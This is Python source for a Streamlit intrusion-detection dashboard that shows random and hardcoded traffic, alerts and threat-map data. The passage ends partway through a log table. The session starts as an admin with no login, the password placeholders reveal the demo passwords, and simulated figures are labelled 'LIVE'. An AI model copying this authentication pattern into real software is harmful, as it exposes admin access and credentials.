"""
gui_app.py  –  Network Intrusion Detection System  |  Dark SOC Dashboard
Inspired by: https://www.figma.com/community/file/1542069075646960615/network-traffic-dashboard

Run:  streamlit run gui_app.py
"""

import os, sys, warnings, random, math
from datetime import datetime, timedelta
from pathlib import Path

warnings.filterwarnings("ignore")
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import streamlit as st
import pandas as pd
import numpy as np
import plotly.graph_objects as go
import plotly.express as px
from plotly.subplots import make_subplots
import joblib

# ─── Page config ──────────────────────────────────────────────────────────────
st.set_page_config(
    page_title="NIDS · Network Intrusion Detection",
    page_icon="🛡️",
    layout="wide",
    initial_sidebar_state="expanded",
)

# ─── Paths ────────────────────────────────────────────────────────────────────
BASE_DIR    = Path(__file__).parent
MODELS_DIR  = BASE_DIR / "models" / "saved"
RESULTS_DIR = BASE_DIR / "reports" / "results"
FIGURES_DIR = BASE_DIR / "reports" / "figures"
DATA_DIR    = BASE_DIR / "data" / "raw"

# ─── Design tokens (matches Figma palette exactly) ────────────────────────────
BG        = "#0D1117"
CARD_BG   = "#161B27"
CARD_ALT  = "#1A2035"
BORDER    = "#1E2D45"
CYAN      = "#00C9FF"
PURPLE    = "#7B61FF"
GREEN     = "#00E5A0"
ORANGE    = "#FF8C42"
RED       = "#FF4D4D"
YELLOW    = "#FFD93D"
GRAY      = "#4A5568"
TEXT_PRI  = "#FFFFFF"
TEXT_SEC  = "#8892A4"

# ══════════════════════════════════════════════════════════════════════════════
#  GLOBAL CSS
# ══════════════════════════════════════════════════════════════════════════════
st.markdown(f"""
<style>
/* ── Reset & Base ── */
html, body, [data-testid="stAppViewContainer"] {{
    background-color: {BG} !important;
    color: {TEXT_PRI};
    font-family: 'Inter', 'Segoe UI', sans-serif;
}}
[data-testid="stSidebar"] {{
    background-color: #0A0E1A !important;
    border-right: 1px solid {BORDER};
}}
[data-testid="stSidebar"] * {{ color: {TEXT_SEC} !important; }}
[data-testid="stSidebar"] .sidebar-active {{ color: {CYAN} !important; }}
section[data-testid="stSidebar"] > div {{ padding-top: 0 !important; }}
[data-testid="stHeader"] {{ background: {BG} !important; }}
/* ── Hide default Streamlit chrome ── */
#MainMenu, footer, header {{ visibility: hidden; }}
/* ── Metric cards ── */
.kpi-card {{
    background: {CARD_BG};
    border: 1px solid {BORDER};
    border-radius: 10px;
    padding: 18px 20px 14px 20px;
    position: relative;
    overflow: hidden;
}}
.kpi-card::before {{
    content: '';
    position: absolute;
    top: 0; left: 0; right: 0;
    height: 3px;
}}
.kpi-cyan::before   {{ background: {CYAN}; }}
.kpi-purple::before {{ background: {PURPLE}; }}
.kpi-red::before    {{ background: {RED}; }}
.kpi-orange::before {{ background: {ORANGE}; }}
.kpi-yellow::before {{ background: {YELLOW}; }}
.kpi-green::before  {{ background: {GREEN}; }}
.kpi-icon {{ font-size: 1.5rem; margin-bottom: 6px; }}
.kpi-value {{
    font-size: 1.9rem; font-weight: 700;
    color: {TEXT_PRI}; line-height: 1;
}}
.kpi-label {{
    font-size: 0.72rem; color: {TEXT_SEC};
    text-transform: uppercase; letter-spacing: 0.06em;
    margin-top: 4px;
}}
.kpi-delta-pos {{ color: {GREEN};  font-size: 0.75rem; font-weight: 600; }}
.kpi-delta-neg {{ color: {RED};    font-size: 0.75rem; font-weight: 600; }}
.kpi-delta-warn{{ color: {ORANGE}; font-size: 0.75rem; font-weight: 600; }}
/* ── Panel cards ── */
.panel {{
    background: {CARD_BG};
    border: 1px solid {BORDER};
    border-radius: 10px;
    padding: 20px;
    margin-bottom: 16px;
}}
.panel-title {{
    font-size: 0.9rem; font-weight: 600;
    color: {TEXT_PRI}; text-transform: uppercase;
    letter-spacing: 0.08em; margin-bottom: 14px;
}}
/* ── Status badges ── */
.badge {{
    display: inline-block; padding: 2px 10px;
    border-radius: 20px; font-size: 0.65rem;
    font-weight: 700; text-transform: uppercase; letter-spacing: 0.06em;
}}
.badge-safe    {{ background: rgba(0,229,160,0.15); color: {GREEN};  border: 1px solid {GREEN}; }}
.badge-warn    {{ background: rgba(255,140,66,0.15); color: {ORANGE};border: 1px solid {ORANGE};}}
.badge-block   {{ background: rgba(255,77,77,0.15);  color: {RED};   border: 1px solid {RED};  }}
.badge-normal  {{ background: rgba(0,201,255,0.15);  color: {CYAN};  border: 1px solid {CYAN}; }}
/* ── Alert feed ── */
.alert-item {{
    display: flex; align-items: flex-start;
    padding: 10px 12px; margin-bottom: 8px;
    border-radius: 8px; border-left: 3px solid;
    background: {CARD_ALT};
}}
.alert-crit  {{ border-color: {RED};    }}
.alert-warn  {{ border-color: {ORANGE}; }}
.alert-info  {{ border-color: {YELLOW}; }}
.alert-ok    {{ border-color: {GREEN};  }}
.alert-title {{ font-size: 0.78rem; font-weight: 600; color: {TEXT_PRI}; }}
.alert-time  {{ font-size: 0.68rem; color: {TEXT_SEC}; margin-top: 2px; }}
/* ── Top nav bar ── */
.topbar {{
    background: {CARD_BG};
    border: 1px solid {BORDER};
    border-top: 3px solid {CYAN};
    padding: 12px 20px; display: flex; align-items: center;
    justify-content: space-between; margin-bottom: 0;
    border-radius: 10px;
}}
.topbar-title {{ font-size: 1.1rem; font-weight: 700; color: {TEXT_PRI}; }}
.topbar-right {{ display: flex; align-items: center; gap: 16px; color: {TEXT_SEC}; font-size: 0.8rem; }}
[data-testid="stPopover"] > button,
[data-testid="stSelectbox"] [data-baseweb="select"] > div {{
    background-color: {CARD_BG} !important;
    border: 1px solid {BORDER} !important;
    color: {TEXT_PRI} !important;
    border-radius: 8px !important;
}}
[data-testid="stPopover"] > button:hover {{
    border-color: {CYAN} !important;
    color: {CYAN} !important;
}}
/* ── Log table ── */
.log-table {{
    width: 100%; border-collapse: collapse;
    font-size: 0.75rem; color: {TEXT_SEC};
}}
.log-table th {{
    background: {CARD_ALT}; color: {TEXT_SEC};
    text-transform: uppercase; font-size: 0.65rem;
    letter-spacing: 0.08em; padding: 10px 12px;
    border-bottom: 1px solid {BORDER}; text-align: left;
}}
.log-table td {{
    padding: 9px 12px; border-bottom: 1px solid rgba(30,45,69,0.5);
    color: {TEXT_PRI};
}}
.log-table tr:hover td {{ background: rgba(0,201,255,0.04); }}
.monospace {{ font-family: 'Consolas','Courier New',monospace; font-size: 0.72rem; color: {CYAN}; }}
/* ── Sidebar nav items ── */
.nav-item {{
    display: flex; align-items: center; gap: 10px;
    padding: 10px 16px; border-radius: 8px; cursor: pointer;
    color: {TEXT_SEC}; font-size: 0.85rem; margin-bottom: 4px;
    transition: all 0.2s;
}}
.nav-item:hover {{ background: rgba(0,201,255,0.08); color: {TEXT_PRI}; }}
.nav-active {{
    background: rgba(0,201,255,0.12) !important;
    color: {CYAN} !important;
    border-left: 3px solid {CYAN};
}}
/* ── File Uploader & Tabs Dark Theme ── */
[data-testid="stFileUploader"] section {{
    background-color: {CARD_BG} !important;
    border: 1px dashed {BORDER} !important;
    border-radius: 10px !important;
    color: {TEXT_PRI} !important;
}}
[data-testid="stFileUploader"] small {{ color: {TEXT_SEC} !important; }}
/* ── LIVE pulse ── */
@keyframes pulse {{
    0%   {{ opacity: 1; transform: scale(1); }}
    50%  {{ opacity: 0.5; transform: scale(1.3); }}
    100% {{ opacity: 1; transform: scale(1); }}
}}
.live-dot {{
    display: inline-block; width: 7px; height: 7px;
    background: {RED}; border-radius: 50%;
    animation: pulse 1.4s infinite; margin-right: 5px;
}}
.live-badge {{
    font-size: 0.65rem; font-weight: 700;
    color: {RED}; letter-spacing: 0.1em;
}}
/* ── Progress bar (mini) ── */
.mini-bar-wrap {{ background: {BORDER}; border-radius: 4px; height: 4px; width: 100%; }}
.mini-bar {{ height: 4px; border-radius: 4px; }}
/* ── Time toggle pills ── */
.time-pill {{
    display: inline-block; padding: 3px 10px;
    border-radius: 20px; font-size: 0.7rem; font-weight: 600;
    cursor: pointer; border: 1px solid {BORDER}; color: {TEXT_SEC};
    margin-right: 4px;
}}
.time-pill-active {{
    background: {CYAN}; color: #000; border-color: {CYAN};
}}
/* ── Scroll ── */
::-webkit-scrollbar {{ width: 5px; height: 5px; }}
::-webkit-scrollbar-track {{ background: {BG}; }}
::-webkit-scrollbar-thumb {{ background: {BORDER}; border-radius: 4px; }}
</style>
""", unsafe_allow_html=True)


# ══════════════════════════════════════════════════════════════════════════════
#  DATA GENERATORS  (simulate live data when dataset not available)
# ══════════════════════════════════════════════════════════════════════════════
@st.cache_data(ttl=30)
def gen_traffic_series(hours=24):
    np.random.seed(42)
    times = pd.date_range(end=datetime.now(), periods=hours*12, freq="5min")
    inbound  = np.random.randint(200, 900, len(times)) + \
               50 * np.sin(np.linspace(0, 6*math.pi, len(times)))
    outbound = np.random.randint(100, 600, len(times)) + \
               30 * np.cos(np.linspace(0, 6*math.pi, len(times)))
    return pd.DataFrame({"time": times, "inbound": inbound, "outbound": outbound})

@st.cache_data(ttl=60)
def gen_top_ips():
    ips = [f"192.168.{random.randint(1,10)}.{random.randint(1,255)}" for _ in range(8)]
    statuses = ["SAFE","SAFE","SUSPICIOUS","SAFE","BLOCKED","SUSPICIOUS","SAFE","BLOCKED"]
    countries = ["🇺🇸 USA","🇨🇳 China","🇷🇺 Russia","🇩🇪 Germany","🇧🇷 Brazil","🇮🇳 India","🇬🇧 UK","🇰🇷 Korea"]
    protocols = ["HTTPS","TCP","UDP","HTTPS","ICMP","TCP","HTTPS","UDP"]
    volumes   = [random.randint(50,500) for _ in range(8)]
    return pd.DataFrame({
        "IP Address": ips, "Country": countries,
        "Protocol": protocols, "Volume (MB)": volumes, "Status": statuses
    })

@st.cache_data(ttl=60)
def gen_logs(n=20):
    now = datetime.now()
    rows = []
    for i in range(n):
        t = now - timedelta(seconds=i*15)
        src = f"192.168.{random.randint(1,5)}.{random.randint(1,255)}"
        dst = random.choice(["8.8.8.8","1.1.1.1","185.23.44.12","104.16.0.0","172.217.0.0"])
        proto = random.choice(["TCP","UDP","ICMP","DNS","HTTPS"])
        port  = random.choice([80,443,53,22,3389,445])
        size  = f"{random.randint(1,900)}.{random.randint(0,9)}KB"
        action= random.choice(["ALLOW","ALLOW","ALLOW","BLOCK","MONITOR"])
        flag  = random.choice(["SYN","ACK","FIN","—","RST"])
        rows.append([t.strftime("%H:%M:%S"), src, dst, proto, port, size, action, flag])
    return pd.DataFrame(rows, columns=["Time","Source IP","Dest IP","Protocol","Port","Bytes","Action","Flags"])

ALERTS = [
    ("CRITICAL", "Port Scan Detected", "192.168.1.45 → multiple ports", "2 min ago", "alert-crit", "🔴"),
    ("CRITICAL", "Brute Force Attempt", "10.0.0.14 → SSH port 22",       "5 min ago", "alert-crit", "🔴"),
    ("WARNING",  "High Traffic Anomaly","10.0.0.12 — 3× normal rate",   "8 min ago", "alert-warn", "🟠"),
    ("WARNING",  "Unusual Protocol Mix","UDP flood detected on VLAN-2",  "12 min ago","alert-warn", "🟠"),
    ("INFO",     "New Device Connected","MAC: AA:BB:CC:DD:EE:FF joined", "15 min ago","alert-info", "🟡"),
    ("INFO",     "GeoIP Block Triggered","CN→ blocked by policy",        "20 min ago","alert-info", "🟡"),
    ("OK",       "Firewall Rule Updated","Rule #482 auto-patched",        "31 min ago","alert-ok",   "🟢"),
    ("OK",       "Certificate Renewed",  "*.corp.internal renewed",       "45 min ago","alert-ok",   "🟢"),
]

GEO_DATA = pd.DataFrame({
    "country": ["China","Russia","United States","Brazil","India","Germany","Iran","North Korea"],
    "attacks": [1842, 1203, 987, 643, 521, 318, 274, 189],
    "iso": ["CHN","RUS","USA","BRA","IND","DEU","IRN","PRK"],
    "lat": [35.86, 61.52, 37.09, -14.24, 20.59, 51.17, 32.43, 40.34],
    "lon": [104.19, 105.32, -95.71, -51.93, 78.96, 10.45, 53.69, 127.51],
})


# ══════════════════════════════════════════════════════════════════════════════
#  PLOTLY THEME HELPER
# ══════════════════════════════════════════════════════════════════════════════
PLOTLY_LAYOUT = dict(
    paper_bgcolor="rgba(0,0,0,0)",
    plot_bgcolor ="rgba(0,0,0,0)",
    font=dict(color=TEXT_SEC, family="Inter, Segoe UI, sans-serif", size=11),
    margin=dict(l=0, r=0, t=10, b=0),
    legend=dict(bgcolor="rgba(0,0,0,0)", font=dict(color=TEXT_SEC)),
    xaxis=dict(gridcolor=BORDER, tickfont=dict(color=TEXT_SEC), showline=False),
    yaxis=dict(gridcolor=BORDER, tickfont=dict(color=TEXT_SEC), showline=False),
)

def apply_theme(fig, **kwargs):
    layout = {**PLOTLY_LAYOUT, **kwargs}
    if "title" in kwargs and "margin" not in kwargs:
        layout["margin"] = dict(l=10, r=10, t=42, b=10)
    fig.update_layout(**layout)
    return fig


# ══════════════════════════════════════════════════════════════════════════════
#  SIDEBAR
# ══════════════════════════════════════════════════════════════════════════════
with st.sidebar:
    # Logo
    st.markdown(f"""
    <div style="padding:20px 16px 10px 16px; border-bottom:1px solid {BORDER}; margin-bottom:12px;">
      <div style="font-size:1.5rem;">🛡️</div>
      <div style="font-size:0.95rem; font-weight:700; color:{TEXT_PRI}; margin-top:4px;">NIDS</div>
      <div style="font-size:0.65rem; color:{TEXT_SEC}; letter-spacing:0.08em; text-transform:uppercase;">
        Network Intrusion Detection
      </div>
    </div>
    """, unsafe_allow_html=True)

    from src.utils.audit_db import ROLE_PERMISSIONS, verify_login, log_event
    if "auth_user" not in st.session_state:
        st.session_state["auth_user"] = "admin"
        st.session_state["auth_role"] = "L3 Admin"

    current_role = st.session_state["auth_role"]
    allowed_pages = ROLE_PERMISSIONS.get(current_role, ROLE_PERMISSIONS["L1 Analyst"])["pages"]

    if "pending_nav_page" in st.session_state:
        st.session_state["nav_page"] = st.session_state.pop("pending_nav_page")

    if "nav_page" not in st.session_state or st.session_state["nav_page"] not in allowed_pages:
        st.session_state["nav_page"] = allowed_pages[0]

    page = st.radio("", allowed_pages, key="nav_page", label_visibility="collapsed")
    st.caption(f"🔐 Access: **{ROLE_PERMISSIONS.get(current_role, {}).get('tier', current_role)}**")

    cicids_count = len(list((DATA_DIR / "cicids2017").glob("*.csv"))) if (DATA_DIR / "cicids2017").exists() else 0
    st.markdown(f"""
    <div style="margin-top:16px; padding:14px 16px; background:{CARD_ALT};
         border-radius:8px; border:1px solid {BORDER};">
      <div style="font-size:0.68rem; color:{TEXT_SEC}; text-transform:uppercase;
           letter-spacing:0.08em; margin-bottom:8px;">Dataset Status</div>
      <div style="font-size:0.75rem; color:{'#00E5A0' if (DATA_DIR/'KDDTrain+.txt').exists() else RED}">
        {'✅ KDDTrain+.txt' if (DATA_DIR/'KDDTrain+.txt').exists() else '❌ KDDTrain+.txt missing'}
      </div>
      <div style="font-size:0.75rem; margin-top:4px;
           color:{'#00E5A0' if (DATA_DIR/'KDDTest+.txt').exists() else RED}">
        {'✅ KDDTest+.txt' if (DATA_DIR/'KDDTest+.txt').exists() else '❌ KDDTest+.txt missing'}
      </div>
      <div style="font-size:0.75rem; margin-top:4px;
           color:{'#00E5A0' if cicids_count > 0 else ORANGE}">
        {f'✅ CICIDS-2017 ({cicids_count} CSVs)' if cicids_count > 0 else '⚪ CICIDS-2017 (0 CSVs)'}
      </div>
    </div>
    """, unsafe_allow_html=True)

    with st.expander(f"👤 {st.session_state['auth_user']} ({st.session_state['auth_role']})", expanded=False):
        u_in = st.text_input("Username", value=st.session_state["auth_user"], key="rbac_u")
        p_in = st.text_input("Password", type="password", placeholder="admin123 / resp123 / analyst123", key="rbac_p")
        if st.button("Switch Account", key="rbac_btn", use_container_width=True):
            ok, role = verify_login(u_in, p_in)
            if ok:
                st.session_state["auth_user"] = u_in.strip().lower()
                st.session_state["auth_role"] = role
                st.session_state["pending_nav_page"] = "🏠  Dashboard"
                log_event(st.session_state["auth_user"], "LOGIN", action_taken=f"Role={role}")
                st.success(f"Signed in as {role}")
                st.rerun()
            else:
                st.error("Invalid credentials")


# ══════════════════════════════════════════════════════════════════════════════
#  HELPERS
# ══════════════════════════════════════════════════════════════════════════════
def kpi_card(title, value, delta, delta_type, icon, color_cls):
    delta_cls = {"pos": "kpi-delta-pos", "neg": "kpi-delta-neg", "warn": "kpi-delta-warn"}[delta_type]
    arrow     = "▲" if delta_type == "pos" else ("▼" if delta_type == "neg" else "●")
    return f"""
    <div class="kpi-card kpi-{color_cls}">
      <div class="kpi-icon">{icon}</div>
      <div class="kpi-value">{value}</div>
      <div class="kpi-label">{title}</div>
      <div class="{delta_cls}" style="margin-top:6px;">{arrow} {delta}</div>
    </div>"""

def panel_wrap(content, title=None, extra_header=""):
    hdr = f'<div class="panel-title">{title}{extra_header}</div>' if title else ""
    return f'<div class="panel">{hdr}{content}</div>'

def badge(text):
    cls = {"SAFE":"badge-safe","SUSPICIOUS":"badge-warn","BLOCKED":"badge-block","NORMAL":"badge-normal"}.get(text,"badge-normal")
    return f'<span class="badge {cls}">{text}</span>'

def action_badge(text):
    cls = {"ALLOW":"badge-safe","BLOCK":"badge-block","MONITOR":"badge-warn"}.get(text,"badge-normal")
    return f'<span class="badge {cls}">{text}</span>'

def top_nav(title, subtitle=""):
    now = datetime.now().strftime("%d %b %Y  %H:%M")
    unread = st.session_state.get("unread_alerts", 3)
    if "time_range" not in st.session_state:
        st.session_state["time_range"] = "Last 24 Hours"
    auth_user = st.session_state.get("auth_user", "admin").title()
    auth_role = st.session_state.get("auth_role", "L3 Admin")
    role_clr = CYAN if "L3" in auth_role else (ORANGE if "L2" in auth_role else YELLOW)

    col_bar, col_time, col_bell, col_user = st.columns([5.2, 1.8, 1.5, 1.5], vertical_alignment="center")
    with col_bar:
        st.markdown(f"""
        <div class="topbar" style="margin-bottom:0;">
          <div>
            <div class="topbar-title">{title}</div>
            {'<div style="font-size:0.72rem;color:'+TEXT_SEC+';">'+subtitle+'</div>' if subtitle else ''}
          </div>
          <div class="topbar-right">
            <span class="badge" style="border:1px solid {role_clr};color:{role_clr};">{auth_role}</span>
            <span>🕐 {now}</span>
          </div>
        </div>""", unsafe_allow_html=True)
    with col_time:
        st.selectbox(
            "Time Range",
            ["Last 1 Hour", "Last 6 Hours", "Last 24 Hours", "Last 7 Days"],
            key="time_range",
            label_visibility="collapsed",
        )
    with col_bell:
        label = f"🔔 {unread} Alerts" if unread > 0 else "🔔 0 Alerts"
        with st.popover(label, use_container_width=True):
            st.markdown(f"**🚨 Recent Security Alerts ({unread} unread)**")
            for sev, atitle, desc, ago, _, icon in ALERTS[:3]:
                st.markdown(f"{icon} **{atitle}**  \n`{sev}` · {desc} *({ago})*")
            if st.button("✓ Mark all read", key=f"mark_read_{title}", use_container_width=True):
                st.session_state["unread_alerts"] = 0
                st.rerun()
            st.caption("Open **🛡️ Threats & Alerts** in the sidebar for full details.")
    with col_user:
        with st.popover(f"👤 {auth_user}", use_container_width=True):
            st.markdown(f"**Signed in as:** `{auth_user}`  \n**Role:** `{auth_role}`")
            from src.utils.audit_db import verify_login, log_event
            u_top = st.text_input("Username", value=auth_user.lower(), key=f"top_u_{title}")
            p_top = st.text_input("Password", type="password", placeholder="admin123 / resp123 / analyst123", key=f"top_p_{title}")
            if st.button("Switch Account", key=f"top_sw_{title}", use_container_width=True):
                ok, role = verify_login(u_top, p_top)
                if ok:
                    st.session_state["auth_user"] = u_top.strip().lower()
                    st.session_state["auth_role"] = role
                    st.session_state["pending_nav_page"] = "🏠  Dashboard"
                    log_event(st.session_state["auth_user"], "LOGIN", action_taken=f"Role={role}")
                    st.success(f"Signed in as {role}")
                    st.rerun()
                else:
                    st.error("Invalid credentials")
    st.markdown("<div style='height:14px'></div>", unsafe_allow_html=True)


# ══════════════════════════════════════════════════════════════════════════════
#  PAGE: DASHBOARD
# ══════════════════════════════════════════════════════════════════════════════
if page == "🏠  Dashboard":
    top_nav("Network Traffic Dashboard", "Real-time intrusion detection & traffic monitoring")

    # ── KPI Cards ─────────────────────────────────────────────────────────────
    c1, c2, c3, c4, c5 = st.columns(5)
    with c1: st.markdown(kpi_card("Total Traffic Today",   "2.84 TB",  "12.4%", "pos",  "⬆⬇", "cyan"),   unsafe_allow_html=True)
    with c2: st.markdown(kpi_card("Active Connections",    "14,392",   "3.2%",  "pos",  "🔗",  "purple"), unsafe_allow_html=True)
    with c3: st.markdown(kpi_card("Threats Blocked",       "247",      "8.1%",  "neg",  "🛡️",  "red"),    unsafe_allow_html=True)
    with c4: st.markdown(kpi_card("Bandwidth Utilization", "78.3%",    "5.6%",  "warn", "📶",  "orange"), unsafe_allow_html=True)
    with c5: st.markdown(kpi_card("Packet Loss Rate",      "0.42%",    "0.1%",  "neg",  "📦",  "yellow"), unsafe_allow_html=True)

    st.markdown("<div style='height:16px'></div>", unsafe_allow_html=True)

    # ── Row 1: Traffic Overview + Protocol Donut ──────────────────────────────
    col_main, col_side = st.columns([7, 3])

    with col_main:
        hrs_map = {"Last 1 Hour": 1, "Last 6 Hours": 6, "Last 24 Hours": 24, "Last 7 Days": 168}
        sel_hrs = hrs_map.get(st.session_state.get("time_range", "Last 24 Hours"), 24)
        df_t = gen_traffic_series(hours=sel_hrs)
        fig = go.Figure()
        fig.add_trace(go.Scatter(
            x=df_t["time"], y=df_t["inbound"], name="Inbound",
            line=dict(color=CYAN, width=2),
            fill="tozeroy", fillcolor=f"rgba(0,201,255,0.10)",
            hovertemplate="<b>Inbound</b>: %{y:.0f} MB<extra></extra>"
        ))
        fig.add_trace(go.Scatter(
            x=df_t["time"], y=df_t["outbound"], name="Outbound",
            line=dict(color=PURPLE, width=2),
            fill="tozeroy", fillcolor=f"rgba(123,97,255,0.10)",
            hovertemplate="<b>Outbound</b>: %{y:.0f} MB<extra></extra>"
        ))
        apply_theme(fig, height=240,
            legend=dict(orientation="h", yanchor="top", y=1.12, xanchor="right", x=1,
                        bgcolor="rgba(0,0,0,0)", font=dict(color=TEXT_SEC)))
        st.markdown(f"""
        <div class="panel">
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px;">
            <span class="panel-title" style="margin-bottom:0">📈 Network Traffic Overview</span>
            <span>
              <span class="time-pill time-pill-active">24H</span>
              <span class="time-pill">7D</span>
              <span class="time-pill">30D</span>
            </span>
          </div>
        </div>""", unsafe_allow_html=True)
        st.plotly_chart(fig, use_container_width=True, config={"displayModeBar": False})

    with col_side:
        proto_labels  = ["HTTPS", "TCP", "UDP", "ICMP", "Other"]
        proto_values  = [40, 25, 20, 8, 7]
        proto_colors  = [CYAN, PURPLE, GREEN, ORANGE, GRAY]
        fig2 = go.Figure(go.Pie(
            labels=proto_labels, values=proto_values,
            hole=0.62, marker=dict(colors=proto_colors, line=dict(color=BG, width=2)),
            textinfo="none",
            hovertemplate="<b>%{label}</b>: %{percent}<extra></extra>"
        ))
        fig2.add_annotation(text="Protocol<br>Mix", x=0.5, y=0.5,
                            font=dict(color=TEXT_PRI, size=11, family="Inter"),
                            showarrow=False)
        apply_theme(fig2, height=240,
            legend=dict(orientation="v", x=1.0, y=0.5, font=dict(color=TEXT_SEC, size=10)))
        st.markdown('<div class="panel"><div class="panel-title">🔵 Protocol Distribution</div></div>',
                    unsafe_allow_html=True)
        st.plotly_chart(fig2, use_container_width=True, config={"displayModeBar": False})

    # ── Row 2: Geo Map + Top IPs ──────────────────────────────────────────────
    col_map, col_ips = st.columns([7, 3])

    with col_map:
        fig3 = go.Figure()
        fig3.add_trace(go.Choropleth(
            locations=GEO_DATA["iso"],
            z=GEO_DATA["attacks"],
            colorscale=[[0,"#1A2035"],[0.3,"#4A1035"],[0.6,"#8B0000"],[1,RED]],
            showscale=False,
            marker_line_color=BORDER, marker_line_width=0.5,
            hovertemplate="<b>%{location}</b><br>Attacks: %{z:,}<extra></extra>"
        ))
        fig3.add_trace(go.Scattergeo(
            lat=GEO_DATA["lat"], lon=GEO_DATA["lon"],
            text=GEO_DATA["country"],
            mode="markers",
            marker=dict(size=GEO_DATA["attacks"]/100, color=RED,
                        opacity=0.75, line=dict(color=ORANGE, width=1)),
            hovertemplate="<b>%{text}</b><br>%{marker.size:.0f}× intensity<extra></extra>"
        ))
        fig3.update_geos(
            bgcolor=BG, showland=True, landcolor="#0F1E35",
            showocean=True, oceancolor="#080D18",
            showframe=False, showcoastlines=True, coastlinecolor=BORDER,
            projection_type="natural earth"
        )
        apply_theme(fig3, height=280, geo=dict(bgcolor=BG))
        st.markdown(f"""
        <div class="panel">
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:4px;">
            <span class="panel-title" style="margin-bottom:0">🌐 Global Threat Map</span>
            <span><span class="live-dot"></span><span class="live-badge">LIVE</span></span>
          </div>
        </div>""", unsafe_allow_html=True)
        st.plotly_chart(fig3, use_container_width=True, config={"displayModeBar": False})

    with col_ips:
        df_ips = gen_top_ips()
        st.markdown(f'<div class="panel"><div class="panel-title">🔝 Top Talkers</div>', unsafe_allow_html=True)
        max_vol = df_ips["Volume (MB)"].max()
        for _, row in df_ips.iterrows():
            pct  = int(row["Volume (MB)"] / max_vol * 100)
            bcls = {"SAFE": "badge-safe", "SUSPICIOUS": "badge-warn", "BLOCKED": "badge-block"}[row["Status"]]
            bar_col = {"SAFE": GREEN, "SUSPICIOUS": ORANGE, "BLOCKED": RED}[row["Status"]]
            st.markdown(f"""
            <div style="margin-bottom:10px; padding:8px 10px; background:{CARD_ALT};
                 border-radius:6px; border:1px solid {BORDER};">
              <div style="display:flex;justify-content:space-between;align-items:center;">
                <span class="monospace">{row['IP Address']}</span>
                <span class="badge {bcls}">{row['Status']}</span>
              </div>
              <div style="font-size:0.65rem; color:{TEXT_SEC}; margin:3px 0;">
                {row['Country']} · {row['Protocol']} · {row['Volume (MB)']}MB
              </div>
              <div class="mini-bar-wrap">
                <div class="mini-bar" style="width:{pct}%;background:{bar_col};"></div>
              </div>
            </div>""", unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)

    # ── Row 3: App Bandwidth + Alert Feed + Health Gauge ─────────────────────
    col_bw, col_alerts, col_health = st.columns([4, 4, 2])

    with col_bw:
        apps = ["YouTube","Microsoft 365","Netflix","Zoom","Chrome","Slack","Teams","Dropbox"]
        bw   = [480, 320, 290, 210, 180, 140, 110, 75]
        fig4 = go.Figure(go.Bar(
            x=bw, y=apps, orientation="h",
            marker=dict(color=bw, colorscale=[[0,PURPLE],[1,CYAN]],
                        line=dict(color="rgba(0,0,0,0)")),
            text=[f"{v}MB" for v in bw], textposition="outside",
            textfont=dict(color=TEXT_SEC, size=10),
            hovertemplate="<b>%{y}</b>: %{x}MB<extra></extra>"
        ))
        apply_theme(fig4, height=260, xaxis=dict(showgrid=False, showticklabels=False),
                    yaxis=dict(gridcolor="rgba(0,0,0,0)"))
        st.markdown('<div class="panel"><div class="panel-title">📊 Top Apps by Bandwidth</div></div>',
                    unsafe_allow_html=True)
        st.plotly_chart(fig4, use_container_width=True, config={"displayModeBar": False})

    with col_alerts:
        st.markdown(f"""
        <div class="panel">
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px;">
            <span class="panel-title" style="margin-bottom:0">🚨 Threat Alert Feed</span>
            <span><span class="live-dot"></span><span class="live-badge">LIVE</span></span>
          </div>""", unsafe_allow_html=True)
        for sev, title, desc, ago, cls, icon in ALERTS[:6]:
            sev_color = {
                "CRITICAL":RED,"WARNING":ORANGE,"INFO":YELLOW,"OK":GREEN
            }.get(sev, CYAN)
            st.markdown(f"""
            <div class="alert-item {cls}">
              <div style="flex:1">
                <div style="display:flex;justify-content:space-between;">
                  <span class="alert-title">{icon} {title}</span>
                  <span class="alert-time">{ago}</span>
                </div>
                <div class="alert-time" style="margin-top:3px;">{desc}</div>
              </div>
            </div>""", unsafe_allow_html=True)
        st.markdown("</div>", unsafe_allow_html=True)
        if st.session_state.get("auth_role") in ("L2 Responder", "L3 Admin"):
            if st.button("View all alerts →", key="view_all_alerts_btn", use_container_width=True):
                st.session_state["pending_nav_page"] = "🛡️  Threats & Alerts"
                st.rerun()
        else:
            st.caption("🔒 Full Incident Response (Threats & Alerts) requires L2 Responder or L3 Admin.")

    with col_health:
        health_score = 94
        fig5 = go.Figure(go.Indicator(
            mode="gauge+number",
            value=health_score,
            number=dict(suffix="%", font=dict(color=TEXT_PRI, size=28)),
            gauge=dict(
                axis=dict(range=[0,100], tickcolor=TEXT_SEC, tickfont=dict(color=TEXT_SEC, size=9)),
                bar=dict(color=GREEN if health_score>75 else ORANGE if health_score>50 else RED,
                         thickness=0.25),
                bgcolor="rgba(0,0,0,0)",
                bordercolor="rgba(0,0,0,0)",
                steps=[
                    dict(range=[0,50],  color="rgba(255,77,77,0.08)"),
                    dict(range=[50,75], color="rgba(255,140,66,0.08)"),
                    dict(range=[75,100],color="rgba(0,229,160,0.08)"),
                ],
                threshold=dict(line=dict(color=GREEN, width=2), thickness=0.75, value=health_score)
            )
        ))
        apply_theme(fig5, height=200)
        st.markdown('<div class="panel"><div class="panel-title" style="text-align:center">💚 Network Health</div></div>',
                    unsafe_allow_html=True)
        st.plotly_chart(fig5, use_container_width=True, config={"displayModeBar": False})

    # ── Bottom: Traffic Logs Table ────────────────────────────────────────────
    st.markdown(f"""
    <div class="panel">
      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:12px;">
        <span class="panel-title" style="margin-bottom:0">📋 Live Traffic Logs</span>
        <span style="font-size:0.72rem;color:{CYAN};cursor:pointer;">⬇ Export CSV</span>
      </div>""", unsafe_allow_html=True)

    df_logs = gen_logs(15)
    rows_html = ""
    for _, r in df_logs.iterrows():
        rows_html += f"""<tr>
          <td style="color:{TEXT_SEC}">{r['Time']}</td>
          <td class="monospace">{r['Source IP']}</td>
          <td class="monospace">{r['Dest IP']}</td>
          <td style="color:{CYAN}">{r['Protocol']}</td>
          <td style="color:{TEXT_SEC}">{r['Port']}</td>
          <td>{r['Bytes']}</td>
          <td>{action_badge(r['Action'])}</td>
